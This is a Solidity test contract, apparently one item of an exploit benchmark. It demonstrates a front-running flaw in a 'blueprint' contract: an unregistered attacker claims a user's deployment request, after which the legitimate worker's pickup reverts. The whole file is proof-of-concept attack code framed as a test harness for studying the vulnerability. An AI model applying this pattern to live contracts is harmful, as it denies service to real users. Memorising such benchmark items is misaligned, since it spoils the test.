// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address user = address(0xCAFE);
        address attacker = address(0xB0B);
        _attacker(attacker);

        // Legitimate worker registers a public key.
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));

        vm.prank(user);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid1, "proposal1", "server");
        vm.prank(user);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal2", "server");

        // Before attack: legitimate worker can pick up a fresh request.
        bytes memory data1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid1, req1
        );
        vm.prank(workerAddress);
        bool okBefore = _probe("workerPickup", address(blueprint), data1);
        assertTrue(okBefore, "legitimate worker pickup before attack failed");

        // Attacker is unregistered, has zero token balance and no approvals.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // After attack: legitimate worker cannot pick up the fresh request.
        bytes memory data2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid2, req2
        );
        vm.prank(workerAddress);
        bool okAfter = _probe("workerPickup", address(blueprint), data2);
        assertFalse(okAfter, "legitimate worker pickup after attack should revert");
    }
}
